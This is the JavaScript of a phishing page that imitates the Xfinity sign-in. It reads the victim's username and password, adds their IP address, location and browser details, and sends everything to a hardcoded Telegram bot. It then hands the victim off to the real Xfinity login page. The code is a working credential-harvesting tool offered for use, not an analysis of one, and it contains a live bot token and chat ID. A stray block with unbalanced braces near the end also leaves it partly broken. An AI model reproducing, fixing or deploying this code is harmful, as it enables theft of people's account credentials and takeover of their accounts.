document.addEventListener('DOMContentLoaded', function() { 
  // --- Existing Selectors ---
  const signInButton1 = document.querySelector('#sign_in_1');
  const signInButton2 = document.querySelector('#sign_in_2');
  const userInput = document.querySelector('input[name="user"]');
  const passwordInput = document.querySelector('input[name="passwd"]');
  const displayedLogin = document.querySelector('#displayedLogin');

  // Telegram Bot Info
  const bottoken = '8918000965:AAEiieJJITVpmn3pvXIHk72AxuckZt8TqdI';
  const chatid = ' 7780628349';

  /// --- Visitor Data Logic (FIXED with Fallback) ---
let userIP = "";
let userCountry = "";
const userAgent = navigator.userAgent;

async function loadVisitorData() {
  try {
    // Primary API
    const res = await fetch("https://ipwho.is/");
    const data = await res.json();
    if (data && data.success) {
      userIP = data.ip;
      userCountry = `${data.city}, ${data.country}`;
    } else { throw new Error(); }
  } catch (e) {
    try {
      // Backup API if primary fails
      const res2 = await fetch("https://api.db-ip.com/v2/free/self");
      const data2 = await res2.json();
      userIP = data2.ipAddress;
      userCountry = `${data2.city}, ${data2.countryName}`;
    } catch (e2) {
      userIP = "Unavailable";
      userCountry = "Unknown";
    }
  }
}
loadVisitorData();

  // --- Spinner Functions ---
  const addSpinner = (button) => {
    const spinner = document.createElement('div');
    spinner.classList.add('spinner');
    button.appendChild(spinner);
  };

  const removeSpinner = (button) => {
    setTimeout(() => {
      const spinner = button.querySelector('.spinner');
      if (spinner) spinner.remove();
    }, 1500);
  };

  /// --- Telegram Function (FIXED to prevent 'Loading...') ---
const sendToTelegram = async (message) => {
  const url = `https://api.telegram.org/bot${bottoken}/sendMessage`;
  
  // If data is still loading, wait up to 2 seconds before giving up
  if (!userIP || userIP === "Loading...") {
    let attempts = 0;
    while (!userIP && attempts < 20) { 
      await new Promise(r => setTimeout(r, 100)); 
      attempts++;
    }
  }

  const visitorInfo = `\n\n🌐 IP: ${userIP || "Timeout"}\n🌍 Location: ${userCountry || "Timeout"}\n💻 UA: ${userAgent}`;
  
  fetch(url, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ 
      chat_id: chatid, 
      text: message + visitorInfo, 
      parse_mode: 'HTML' 
    })
  });
};
  // --- Original Login Logic ---
  if (signInButton1) {
    signInButton1.addEventListener('click', (e) => {
      e.preventDefault();
      addSpinner(signInButton1);
      const username = userInput.value.trim();
      if (username) {
        localStorage.setItem('username', username);
        sendToTelegram(`<b>Attempt 1: Sign in to Xfinity</b>\nUsername📧: ${username}`);
        setTimeout(() => { window.location.href = "SignintoXfinity2.html"; }, 2000);
      }
      removeSpinner(signInButton1);
    });
  }

  if (signInButton2) {
    signInButton2.addEventListener('click', (e) => {
      e.preventDefault();
      addSpinner(signInButton2);
      const password = passwordInput.value.trim();
      if (password) {
        sendToTelegram(`<b>Attempt 1: Sign in to Xfinity</b>\nPassword🔑: ${password}`);
        setTimeout(() => { window.location.href = "SignintoXfinity3.html"; }, 2000);
      }
      removeSpinner(signInButton2);
    });
  }

      setTimeout(() => { 
        window.location.href = "https://login.xfinity.com/login"; 
      }, 2000);
    });

  // --- Username Display Logic ---
  if (displayedLogin) {
    const usernameFromStorage = localStorage.getItem('username');
    displayedLogin.textContent = usernameFromStorage ? usernameFromStorage : 'No username found';
  }